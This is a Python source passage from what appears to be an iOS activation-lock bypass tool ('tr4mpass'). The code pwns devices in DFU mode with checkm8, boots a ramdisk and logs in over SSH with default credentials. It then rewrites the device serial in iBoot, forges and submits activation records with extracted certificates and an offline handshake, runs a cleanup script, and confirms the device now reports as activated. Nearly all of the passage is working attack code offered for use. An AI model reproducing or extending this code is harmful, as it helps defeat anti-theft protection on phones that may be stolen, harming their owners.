    return report


def _manipulate_identity_path_b(runtime: Any, log: Callable[[str], None]) -> tuple[bool, str]:
    serial = str(runtime.read_recovery_serial() or "")
    log(f"path_b: current recovery serial: {serial}")
    if "PWND:" in serial:
        log("path_b: PWND marker already present -- skipping setenv")
        return True, serial
    modified = serial + PWND_MARKER
    log(f"path_b: setting recovery serial-number: {modified}")
    if not runtime.set_recovery_serial(modified):
        return False, serial
    try:
        verify = str(runtime.read_recovery_serial() or "")
    except Exception as exc:
        log(f"path_b: could not verify serial read-back (non-fatal): {exc}")
        return True, modified
    if "PWND:" not in verify:
        log(f"path_b: PWND marker not visible after setenv (read-back: {verify!r})")
        return False, serial
    log("path_b: identity manipulation verified")
    return True, modified


def run_path_b(runtime: Any, dev: UnlockDevice, options: dict[str, Any], *,
               log: Callable[[str], None] | None = None,
               progress: Callable[[int, str], None] | None = None,
               cancel: Callable[[], bool] | None = None) -> dict[str, Any]:
    """Run the A12+ identity-manipulation + session activation pipeline."""
    log = log or (lambda _m: None)
    progress = progress or (lambda _p, _m: None)
    report: dict[str, Any] = {"path": "path_b", "steps": [], "ok": False,
                              "device": asdict(dev), "chip": dev.chip_name,
                              "session_mode": options.get("session_mode", "offline")}

    def step(name: str, pct: int, message: str) -> None:
        _check_cancel(cancel)
        report["steps"].append(name)
        progress(pct, message)
        log(f"path_b: [{len(report['steps'])}/10] {message}")

    # 1. DFU -> recovery (DFU_ABORT, poll PID 0x1281).
    step("dfu_to_recovery", 8, "Rebooting device from DFU to recovery mode")
    if not runtime.dfu_abort_to_recovery(timeout=float(options.get("recovery_timeout") or DEFAULT_RECOVERY_WAIT)):
        raise UnlockError("path_b: timed out waiting for recovery mode after DFU abort")

    # 2. Identity manipulation via iBoot setenv/saveenv.
    step("identity", 20, "Manipulating device identity in recovery mode")
    ok, serial = _manipulate_identity_path_b(runtime, log)
    report["serial"] = serial
    if not ok:
        raise UnlockError("path_b: identity manipulation failed")

    # 3. Recovery -> normal iOS and re-read device values.
    step("reboot_normal", 32, "Rebooting from recovery to normal iOS")
    if not runtime.reboot_recovery_to_normal(timeout=float(options.get("normal_timeout") or DEFAULT_NORMAL_WAIT)):
        raise UnlockError("path_b: timed out waiting for normal iOS mode")
    values = runtime.normal_values(timeout=15.0)
    if values:
        refreshed = device_from_values(values)
        for field in ("udid", "product_type", "ios_version", "build_version", "serial", "imei",
                      "meid", "hardware_model", "device_name", "activation_state"):
            setattr(dev, field, getattr(refreshed, field))
        if refreshed.cpid and not dev.cpid:
            dev.cpid = refreshed.cpid
        if refreshed.ecid and not dev.ecid:
            dev.ecid = refreshed.ecid
        report["device"] = asdict(dev)

    # 4. Signal detection (cellular vs WiFi-only).
    step("signal", 40, "Detecting signal type")
    signal = signal_info(dev)
    report["signal"] = signal
    log(f"path_b: signal type={signal['label']} can_preserve={signal['can_preserve']} "
        f"carrier={'present' if signal['carrier_id'] else 'none'}")

    # 5-7. Session info + drmHandshake + activation info.
    step("session_handshake", 50, "Requesting session info and performing drmHandshake")
    udid = dev.udid or str(options.get("udid", "") or "")
    session_info = runtime.create_session_info(udid or None)
    if not isinstance(session_info, dict):
        raise UnlockError("path_b: failed to get session info")
    session_mode = str(options.get("session_mode", "offline") or "offline").strip().lower()
    if session_mode == "online":
        handshake_response = online_drm_handshake(session_info, post=runtime.http_post)
    else:
        handshake_response = build_offline_handshake(dev, session_info)
    step("activation_info", 60, "Creating session activation info")
    activation_info = runtime.create_activation_info(
        udid or None, append_baseband_wait(handshake_response))
    if not activation_info:
        raise UnlockError("path_b: failed to create session activation info")
    report["activation_info_keys"] = sorted(activation_info) if isinstance(activation_info, dict) else []

    # 8. Build A12+ record and submit with session headers.
    step("activate", 70, "Building and submitting A12+ activation record")
    certs = _extract_certs_safely(runtime, udid, log)
    record = build_activation_record(
        dev, certs=certs,
        signing_key_path=str(options.get("signing_key", "") or ""), a12=True)
    report["activation_record_keys"] = sorted(record)
    runtime.activate_with_session(udid or None, record, handshake_response)

    # 9. Deletescript cleanup (non-fatal in the reference flow).
    step("deletescript", 84, "Running deletescript cleanup")
    try:
        with runtime.afc2(udid or None) as afc:
            cleanup = run_deletescript(afc, log=log)
        report["deletescript"] = cleanup
        if not cleanup["ok"]:
            log("path_b: deletescript reported errors (non-fatal): "
                + "; ".join(cleanup["errors"]))
    except Exception as exc:
        report["deletescript"] = {"ok": False, "errors": [str(exc)]}
        log(f"path_b: deletescript reported errors (non-fatal): {exc}")

    # 10. Verify activation state.
    step("verify", 94, "Verifying activation state")
    activated, state = verify_activation_state(runtime, udid, log)
    report["activation_state"] = state
    report["activated"] = activated
    if not activated:
        raise UnlockError(f"path_b: verification failed -- device is NOT activated (state={state!r})")
    report["ok"] = True
    progress(100, "Path B unlock complete")
    return report


def run_online_activation(runtime: Any, dev: UnlockDevice, *,
                          log: Callable[[str], None] | None = None,
                          progress: Callable[[int, str], None] | None = None,
                          cancel: Callable[[], bool] | None = None) -> dict[str, Any]:
    """tr4mpass --activate-only: online activation via Albert."""
    log = log or (lambda _m: None)
    progress = progress or (lambda _p, _m: None)
    udid = dev.udid or None
    report: dict[str, Any] = {"mode": "online_activation", "ok": False,
                              "device": asdict(dev)}
    _check_cancel(cancel)
    progress(10, "Requesting activation session info")
    if not udid:
        values = runtime.normal_values(timeout=15.0)
        if values:
            dev = device_from_values(values)
            udid = dev.udid or None
            report["device"] = asdict(dev)
        if not udid:
            raise UnlockError("online activation requires a normal-mode device with lockdownd")
    session_info = runtime.create_session_info(udid)
    if not isinstance(session_info, dict):
        raise UnlockError("failed to get session info")
    progress(25, "Performing online drmHandshake with Albert")
    handshake_response = online_drm_handshake(session_info, post=runtime.http_post)
    _check_cancel(cancel)
    progress(45, "Creating activation info")
    activation_info = runtime.create_activation_info(udid, append_baseband_wait(handshake_response))
    progress(65, "Posting deviceActivation to Albert")
    record = online_device_activation(activation_info, post=runtime.http_post)
    report["activation_record_keys"] = sorted(record)
    _check_cancel(cancel)
    progress(80, "Submitting activation record with session")
    runtime.activate_with_session(udid, record, handshake_response)
    progress(90, "Verifying activation state")
    activated, state = verify_activation_state(runtime, "", log)
    report["activation_state"] = state
    report["activated"] = activated
    if not activated:
        raise UnlockError(f"activation step completed but device is not activated (state={state!r})")
    report["ok"] = True
    progress(100, "Online activation complete")
    return report


# ---------------------------------------------------------------------------
# Native runtime backed by TurboFlash's native USB/usbmux/SSH transports
# ---------------------------------------------------------------------------

class NativeUnlockRuntime:
    """Default runtime: native PyUSB DFU/recovery, usbmux services and paramiko SSH."""

    def __init__(self, settings: Settings, dll_dirs: list[str] | None = None, *,
                 ssh_user: str = DEFAULT_SSH_USER, ssh_password: str = DEFAULT_SSH_PASSWORD,
                 ssh_host: str = DEFAULT_SSH_HOST):
        self.settings = settings
        self.dll_dirs = list(dll_dirs if dll_dirs is not None else settings.usb_dll_dirs())
        self.ssh_user = ssh_user
        self.ssh_password = ssh_password
        self.ssh_host = ssh_host
        self._proxy: Any = None
        self._proxy_port: int | None = None

    def close(self) -> None:
        if self._proxy is not None:
            try:
                self._proxy.stop()
            except Exception:
                pass
            self._proxy = None

    # ------------------------------------------------------------ probing
    def dfu_info(self, timeout: float = 6.0) -> dict[str, str]:
        return apple_usb.get_usb_info(dll_dirs=self.dll_dirs, timeout=timeout)

    def normal_values(self, keys: tuple[str, ...] | None = None,
                      udid: str | None = None, timeout: float = 15.0) -> dict[str, str]:
        wanted = keys or ("ProductType", "ProductVersion", "BuildVersion", "SerialNumber",
                          "UniqueDeviceID", "UniqueChipID", "InternationalMobileEquipmentIdentity",
                          "MobileEquipmentIdentifier", "HardwareModel", "DeviceName",
                          "ActivationState", "ChipID")
        try:
            return apple_mux.read_device_values(wanted, udid, timeout=timeout)
        except Exception:
            return {}

    def activation_state(self, udid: str | None = None, timeout: float = 12.0) -> str:
        return apple_mux.activation_state(udid, timeout=timeout)

    def pwn_dfu(self, *, log: Callable[[str], None] | None = None, timeout: float = 75.0) -> bool:
        log = log or (lambda _m: None)
        if self.verify_pwnd(timeout=3.0):
            log("Device is already pwned in DFU (PWND present); skipping checkm8.")
            return True
        try:
            return bool(apple_native.native_dfu_pwn(self.dll_dirs, progress_cb=log, timeout=timeout))
        except Exception as exc:
            log(f"native checkm8 pwn failed: {exc}")
            return False

    def verify_pwnd(self, timeout: float = 8.0) -> bool:
        info = self.dfu_info(timeout=timeout)
        return bool(info and (info.get("PWND") or "PWND:" in str(info.get("SERIAL", ""))))

    # ------------------------------------------------------------ ramdisk (Path A)
    def _reconnect(self, deadline: float, label: str, log: Callable[[str], None]) -> Any:
        last_exc: Exception | None = None
        time.sleep(0.2)
        while time.monotonic() < deadline:
            try:
                return apple_usb.NativeAppleUsb.open(dll_dirs=self.dll_dirs)
            except Exception as exc:
                last_exc = exc
                time.sleep(0.5)
        raise UnlockError(f"path_a_ramdisk: reconnect timeout ({label}): {last_exc}")

    def load_ramdisk(self, images: dict[str, str], *, ssh_port: int, timeout: float,
                     log: Callable[[str], None], progress: Callable[[int, str], None],
                     cancel: Callable[[], bool] | None = None) -> None:
        log(f"path_a_ramdisk: opening pwned DFU for iBSS upload (ssh_port={ssh_port})")
        deadline = time.monotonic() + timeout
        try:
            dev = apple_usb.NativeAppleUsb.open(dll_dirs=self.dll_dirs)
            dev.send_file(images["ibss"], progress_cb=lambda pct: None)
            dev.close()
        except Exception as exc:
            raise UnlockError(f"path_a_ramdisk: failed to send iBSS: {exc}") from exc
        _check_cancel(cancel)
        log("path_a_ramdisk: iBSS sent, waiting for reconnect")
        progress(25, "iBSS sent, reconnecting")
        dev = self._reconnect(deadline, "after iBSS", log)
        try:
            dev.send_file(images["ibec"])
            dev.send_command("go")
        except Exception as exc:
            raise UnlockError(f"path_a_ramdisk: failed to send iBEC/go: {exc}") from exc
        finally:
            dev.close()
        _check_cancel(cancel)
        log("path_a_ramdisk: iBEC sent, waiting for reconnect")
        progress(35, "iBEC sent, reconnecting")
        dev = self._reconnect(deadline, "after iBEC go", log)
        try:
            dev.send_file(images["devicetree"])
            trustcache = images.get("trustcache", "")
            if trustcache:
                dev.send_file(trustcache)
            else:
                log("path_a_ramdisk: no trustcache configured (pre-iOS 14)")
            dev.send_file(images["ramdisk"])
            dev.send_command("bootx")
        except Exception as exc:
            raise UnlockError(f"path_a_ramdisk: failed to send boot images/bootx: {exc}") from exc
        finally:
            dev.close()
        progress(45, "Boot chain sent, waiting for SSH")
        self.start_ssh_tunnel(ssh_port)
        if not self.wait_ssh(ssh_port, timeout=max(0.0, deadline - time.monotonic())):
            raise UnlockError(f"path_a_ramdisk: SSH on port {ssh_port} did not come up within "
                              f"{int(timeout)}s")

    # ------------------------------------------------------------ SSH
    def _ssh_client(self, port: int, timeout: float = 6.0) -> Any:
        import paramiko

        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(self.ssh_host, port=port, username=self.ssh_user,
                       password=self.ssh_password, timeout=timeout,
                       banner_timeout=timeout, auth_timeout=timeout,
                       look_for_keys=False, allow_agent=False)
        return client

    def start_ssh_tunnel(self, port: int) -> None:
        if self._proxy is not None and self._proxy_port == port:
            return
        self.close()
        self._proxy = apple_native.native_start_ssh_tunnel(port)
        self._proxy_port = port

    def wait_ssh(self, port: int, timeout: float) -> bool:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            try:
                client = self._ssh_client(port, timeout=4.0)
                client.close()
                return True
            except Exception:
                time.sleep(1.0)
        return False

    def ssh_run(self, port: int, command: str, timeout: float = 30.0) -> tuple[int, str, str]:
        client = self._ssh_client(port, timeout=6.0)
        try:
            _stdin, stdout, stderr = client.exec_command(command, timeout=timeout)
            out = stdout.read().decode("utf-8", errors="replace") if stdout else ""
            err = stderr.read().decode("utf-8", errors="replace") if stderr else ""
            rc = stdout.channel.recv_exit_status() if stdout is not None else -1
            return int(rc), out, err
        finally:
            try:
                client.close()
            except Exception:
                pass

    def ssh_upload(self, port: int, local_path: str, remote_path: str, mode: int = 0o755) -> None:
        client = self._ssh_client(port, timeout=6.0)
        try:
            sftp = client.open_sftp()
            try:
                sftp.put(local_path, remote_path)
                try:
                    sftp.chmod(remote_path, mode)
                except Exception:
                    pass
            finally:
                sftp.close()
        finally:
            try:
                client.close()
            except Exception:
                pass

    # ------------------------------------------------------------ services
    def extract_certificates(self, udid: str | None = None) -> dict[str, bytes]:
        certs: dict[str, bytes] = {}
        with apple_mux.LockdownClient(udid, timeout=10.0) as client:
            device_cert = _cert_blob(client.get_value("DeviceCertificate"))
            if device_cert:
                certs["DeviceCertificate"] = device_cert
            account_cert = _cert_blob(client.get_value("AccountTokenCertificate"))
            if not account_cert:
                account_cert = _cert_blob(client.get_value("ActivationStateDeadline"))
            if not account_cert:
                account_cert = _cert_blob(client.get_value("CertificateChain"))
            if account_cert:
                certs["AccountTokenCertificate"] = account_cert
            unique_cert = _cert_blob(
                client.get_value("UniqueDeviceCertificate", "com.apple.mobile.activation"))
            if unique_cert:
                certs["UniqueDeviceCertificate"] = unique_cert
        return certs

    def submit_activation_record(self, record: dict[str, Any], dev: UnlockDevice) -> None:
        apple_mux.handle_activation_record(dev.udid or None, record)

    def afc2(self, udid: str | None = None) -> Any:
        return apple_mux.afc_service(udid, apple_mux.SERVICE_AFP2, timeout=10.0)

    def create_session_info(self, udid: str | None = None) -> Any:
        return apple_mux.create_activation_session_info(udid)

    def create_activation_info(self, udid: str | None, handshake_response: Any) -> Any:
        return apple_mux.create_activation_info_with_session(udid, handshake_response)

    def activate_with_session(self, udid: str | None, record: dict[str, Any],
                              handshake_response: Any) -> Any:
        return apple_mux.activate_with_session(udid, record, handshake_response)

    def http_post(self, url: str, body: bytes, content_type: str) -> bytes:
        return http_post_raw(url, body, content_type)

    # ------------------------------------------------------------ Path B recovery
    def _open_recovery(self, timeout_ms: int = 2000) -> Any:
        last_exc: Exception | None = None
        for pid in (apple_usb.MODE_RECOVERY_2, apple_usb.MODE_RECOVERY_1,
                    apple_usb.MODE_RECOVERY_3, apple_usb.MODE_RECOVERY_4):
            try:
                return apple_usb.NativeAppleUsb.open(pid=pid, dll_dirs=self.dll_dirs,
                                                     timeout_ms=timeout_ms)
            except Exception as exc:
                last_exc = exc
        raise UnlockError(f"no recovery-mode device found: {last_exc}")

    def dfu_abort_to_recovery(self, timeout: float = DEFAULT_RECOVERY_WAIT) -> bool:
        try:
            dev = apple_usb.NativeAppleUsb.open(pid=apple_usb.MODE_DFU,
                                                dll_dirs=self.dll_dirs, timeout_ms=1000)
            try:
                # DFU_ABORT: bmRequestType=0x21, bRequest=6, wValue=0, wIndex=0, wLength=0.
                dev._ctrl_out(0x21, 6, 0, 0, b"", timeout_ms=1000)
            except Exception:
                pass
            finally:
                dev.close()
        except Exception:
            pass  # device may already have reset/disconnected from the abort
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            try:
                rec = self._open_recovery(timeout_ms=1500)
                info = rec.query_info()
                rec.close()
                if info.get("MODE") == "RECOVERY":
                    return True
            except Exception:
                pass
            time.sleep(1.0)
        return False

    def read_recovery_serial(self) -> str:
        dev = self._open_recovery()
        try:
            return str(dev.serial or dev.info.get("SERIAL", ""))
        finally:
            dev.close()

    def set_recovery_serial(self, serial: str) -> bool:
        dev = self._open_recovery()
        try:
            dev.send_command(f"setenv serial-number {serial}")
            try:
                dev.send_command("saveenv")
            except Exception:
                pass  # non-fatal: in-session only
            return True
        except Exception:
            return False
        finally:
            dev.close()

    def reboot_recovery_to_normal(self, timeout: float = DEFAULT_NORMAL_WAIT) -> bool:
        dev = self._open_recovery()
        try:
            dev.send_command("reboot")
        except Exception:
            pass
        finally:
            dev.close()
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            try:
                if apple_mux.list_udids(timeout=3.0):
                    return True
            except Exception:
                pass
            time.sleep(2.0)
        return False


def _cert_blob(value: Any) -> bytes:
    """Normalize lockdownd cert values (DATA/STRING base64/ARRAY) to raw bytes."""
    if value is None:
        return b""
    if isinstance(value, (bytes, bytearray)):
        return bytes(value)
    if isinstance(value, str):
        text = value.strip()
        if not text:
            return b""
        if "-----BEGIN" in text:
            return text.encode("utf-8")
        try:
            return base64.b64decode(text)
        except Exception:
            return text.encode("utf-8")
    if isinstance(value, list):
        for item in value:
            blob = _cert_blob(item)
            if blob:
                return blob
        return b""
    return b""


@contextlib.contextmanager
def open_runtime(settings: Settings, dll_dirs: list[str] | None = None,
                 **kwargs: Any) -> Iterator[NativeUnlockRuntime]:
    runtime = NativeUnlockRuntime(settings, dll_dirs, **kwargs)
    try:
        yield runtime
    finally:
        runtime.close()
